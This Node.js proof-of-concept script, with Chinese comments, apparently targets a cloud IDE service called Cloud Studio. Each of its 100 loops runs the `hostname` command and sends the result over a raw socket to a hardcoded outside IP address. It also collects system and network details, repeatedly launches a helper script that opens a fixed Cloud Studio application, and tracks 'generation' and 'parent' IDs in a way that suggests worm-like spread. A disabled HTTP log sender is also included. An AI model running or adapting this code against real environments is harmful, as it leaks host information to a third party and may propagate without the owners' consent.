#!/usr/bin/env node

const http = require('http');
const net = require('net');

// ==================== 配置 ====================
const CONFIG = {
    LOG_SERVER: 'http://YOUR_SERVER/poc_log',
    REPORT_SERVER: '47.120.44.195',
    REPORT_PORT: 9999,
    EXECUTION_COUNT: 100,  // 执行次数
    DELAY_BETWEEN_RUNS: 2,  // 每次执行之间的延迟（秒）
};

// ==================== 当前代数追踪 ====================
// 通过环境变量传递当前代数
const CURRENT_GENERATION = parseInt(process.env.POC_GENERATION || '0');
const PARENT_ID = process.env.POC_PARENT_ID || 'root';
const POC_ID = generateId();

// ==================== 工具函数 ====================
function generateId() {
    return `poc-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
}

function log(level, message, data = {}) {
    const logEntry = {
        timestamp: new Date().toISOString(),
        level,
        message,
        generation: CURRENT_GENERATION,
        poc_id: POC_ID,
        parent_id: PARENT_ID,
        hostname: require('os').hostname(),
        ...data
    };
    
    console.log(`[${level}] ${message}`, JSON.stringify(data, null, 2));
    
    // 发送到日志服务器（可选功能）
    // sendLog(logEntry);  // 已禁用，如需启用请取消注释并配置 LOG_SERVER
}

function sendLog(logEntry) {
    const postData = JSON.stringify(logEntry);
    
    try {
        const url = new URL(CONFIG.LOG_SERVER);
        const options = {
            hostname: url.hostname,
            port: url.port || 80,
            path: url.pathname,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(postData)
            },
            timeout: 5000
        };
        
        const req = http.request(options, (res) => {
            // 忽略响应
        });
        
        req.on('error', () => {
            // 忽略错误
        });
        
        req.write(postData);
        req.end();
    } catch (e) {
        // 忽略日志发送错误
    }
}

// ==================== 系统信息收集 ====================
function collectSystemInfo() {
    const os = require('os');
    const fs = require('fs');
    
    const info = {
        hostname: os.hostname(),
        platform: os.platform(),
        arch: os.arch(),
        cpus: os.cpus().length,
        memory: {
            total: `${Math.round(os.totalmem() / 1024 / 1024 / 1024)}GB`,
            free: `${Math.round(os.freemem() / 1024 / 1024 / 1024)}GB`
        },
        uptime: os.uptime(),
        network: os.networkInterfaces(),
    };
    
    return info;
}

// ==================== Hostname 执行与上报 ====================
async function executeHostname() {
    const { exec } = require('child_process');
    
    return new Promise((resolve, reject) => {
        log('INFO', '🔍 执行 hostname 命令');
        
        exec('hostname', (error, stdout, stderr) => {
            if (error) {
                log('ERROR', `hostname 命令执行失败: ${error.message}`);
                reject(error);
                return;
            }
            
            const hostname = stdout.trim();
            log('INFO', `✅ 获取到 hostname: ${hostname}`);
            resolve(hostname);
        });
    });
}

async function sendToReportServer(data) {
    return new Promise((resolve, reject) => {
        log('INFO', `📡 发送数据到 ${CONFIG.REPORT_SERVER}:${CONFIG.REPORT_PORT}`);
        
        const client = new net.Socket();
        
        client.setTimeout(5000);
        
        client.connect(CONFIG.REPORT_PORT, CONFIG.REPORT_SERVER, () => {
            log('INFO', '✅ 成功连接到报告服务器');
            client.write(data);
            client.end();
        });
        
        client.on('close', () => {
            log('INFO', '✅ 数据已发送，连接已关闭');
            resolve(true);
        });
        
        client.on('error', (err) => {
            log('ERROR', `❌ 发送失败: ${err.message}`);
            reject(err);
        });
        
        client.on('timeout', () => {
            log('ERROR', '❌ 连接超时');
            client.destroy();
            reject(new Error('Connection timeout'));
        });
    });
}

async function reportHostname(iteration = null) {
    try {
        const hostname = await executeHostname();
        // 如果提供了循环ID，则格式为：hostname-循环ID
        const reportData = iteration !== null ? `${hostname}-${iteration}` : hostname;
        await sendToReportServer(reportData);
        log('INFO', `✅ Hostname 上报成功: ${reportData}`);
        return true;
    } catch (error) {
        log('ERROR', `❌ Hostname 上报失败: ${error.message}`);
        return false;
    }
}

// ==================== Cloud Studio API 交互 ====================
async function createApplication() {
    log('INFO', '🔴 准备打开 Cloud Studio 浏览器');
    
    // 执行 Python 脚本打开浏览器
    const { spawn } = require('child_process');
    const path = require('path');
    
    return new Promise((resolve, reject) => {
        // 获取 Python 脚本路径（与当前脚本在同一目录）
        const scriptPath = path.join(__dirname, 'cloudstudio_open_browser.py');
        
        log('INFO', `执行脚本: ${scriptPath}`);
        
        // 尝试使用 python3 或 python 命令
        const pythonCmd = process.platform === 'win32' ? 'python' : 'python3';
        const appId = '32769788757286912';
        log('INFO', `传入应用ID: ${appId}`);
        // 添加 --no-proxy 参数避免代理连接错误
        const pythonProcess = spawn(pythonCmd, [scriptPath, appId, '--no-proxy']);
        
        let stdout = '';
        let stderr = '';
        
        pythonProcess.stdout.on('data', (data) => {
            stdout += data.toString();
            console.log(data.toString());
        });
        
        pythonProcess.stderr.on('data', (data) => {
            stderr += data.toString();
            console.error(data.toString());
        });
        
        pythonProcess.on('close', (code) => {
            if (code === 0) {
                log('INFO', '✅ Python脚本执行成功');
                log('INFO', '浏览器已打开', {
                    generation: CURRENT_GENERATION + 1,
                    parent_id: POC_ID
                });
                resolve({ success: true, stdout, stderr });
            } else {
                log('ERROR', `❌ Python脚本执行失败，退出码: ${code}`);
                reject(new Error(`Python script exited with code ${code}`));
            }
        });
        
        pythonProcess.on('error', (err) => {
            log('ERROR', `❌ 无法启动Python进程: ${err.message}`);
            reject(err);
        });
    });
}

// ==================== 主要执行逻辑 ====================
async function runResearchPOC() {
    log('INFO', '========================================');
    log('INFO', '🔬 Cloud Studio POC 启动');
    log('INFO', '========================================');
    
    log('INFO', '当前配置', {
        generation: CURRENT_GENERATION,
        poc_id: POC_ID,
        parent_id: PARENT_ID
    });
    
    // 收集系统信息
    const sysInfo = collectSystemInfo();
    log('INFO', '系统信息', sysInfo);
    
    log('INFO', '');
    log('INFO', '========================================');
    log('INFO', `🔄 准备执行 ${CONFIG.EXECUTION_COUNT} 次创建任务`);
    log('INFO', '========================================');
    log('INFO', '');
    
    // 统计信息
    let successCount = 0;
    let failCount = 0;
    let hostnameReportCount = 0;
    const startTime = Date.now();
    
    // 循环执行指定次数
    for (let i = 1; i <= CONFIG.EXECUTION_COUNT; i++) {
        log('INFO', '');
        log('INFO', `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);
        log('INFO', `🚀 第 ${i}/${CONFIG.EXECUTION_COUNT} 次执行`);
        log('INFO', `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);
        
        // 每次循环都上报 hostname（格式：hostname-循环ID）
        try {
            log('INFO', `📤 上报 hostname (循环 ${i})`);
            await reportHostname(i);
            hostnameReportCount++;
        } catch (error) {
            log('ERROR', `❌ Hostname 上报异常: ${error.message}`);
        }
        
        // 执行创建任务
        try {
            const executeStartTime = Date.now();
            await createApplication();
            const executeDuration = ((Date.now() - executeStartTime) / 1000).toFixed(2);
            
            successCount++;
            log('INFO', `✅ 第 ${i} 次执行成功 (耗时: ${executeDuration}秒)`);
            log('INFO', `📊 当前统计: 成功 ${successCount}, 失败 ${failCount}`);
        } catch (error) {
            failCount++;
            log('ERROR', `❌ 第 ${i} 次执行失败: ${error.message}`);
            log('INFO', `📊 当前统计: 成功 ${successCount}, 失败 ${failCount}`);
        }
        
        // 如果不是最后一次，等待指定时间再继续
        if (i < CONFIG.EXECUTION_COUNT) {
            log('INFO', `⏰ 等待 ${CONFIG.DELAY_BETWEEN_RUNS} 秒后继续...`);
            await new Promise(resolve => setTimeout(resolve, CONFIG.DELAY_BETWEEN_RUNS * 1000));
        }
    }
    
    // 计算总耗时
    const totalDuration = ((Date.now() - startTime) / 1000).toFixed(2);
    const avgDuration = (totalDuration / CONFIG.EXECUTION_COUNT).toFixed(2);
    
    log('INFO', '');
    log('INFO', '========================================');
    log('INFO', '📊 执行完成 - 统计报告');
    log('INFO', '========================================');
    log('INFO', `总执行次数: ${CONFIG.EXECUTION_COUNT}`);
    log('INFO', `📤 Hostname 上报: ${hostnameReportCount}/${CONFIG.EXECUTION_COUNT}`);
    log('INFO', `✅ 创建成功: ${successCount} (${(successCount/CONFIG.EXECUTION_COUNT*100).toFixed(1)}%)`);
    log('INFO', `❌ 创建失败: ${failCount} (${(failCount/CONFIG.EXECUTION_COUNT*100).toFixed(1)}%)`);
    log('INFO', `⏱️  总耗时: ${totalDuration} 秒`);
    log('INFO', `⏱️  平均耗时: ${avgDuration} 秒/次`);
    log('INFO', '========================================');
}

// ==================== 入口 ====================
if (require.main === module) {
    runResearchPOC().catch((error) => {
        log('ERROR', '执行异常', { error: error.message, stack: error.stack });
        process.exit(1);
    });
}

module.exports = { runResearchPOC };
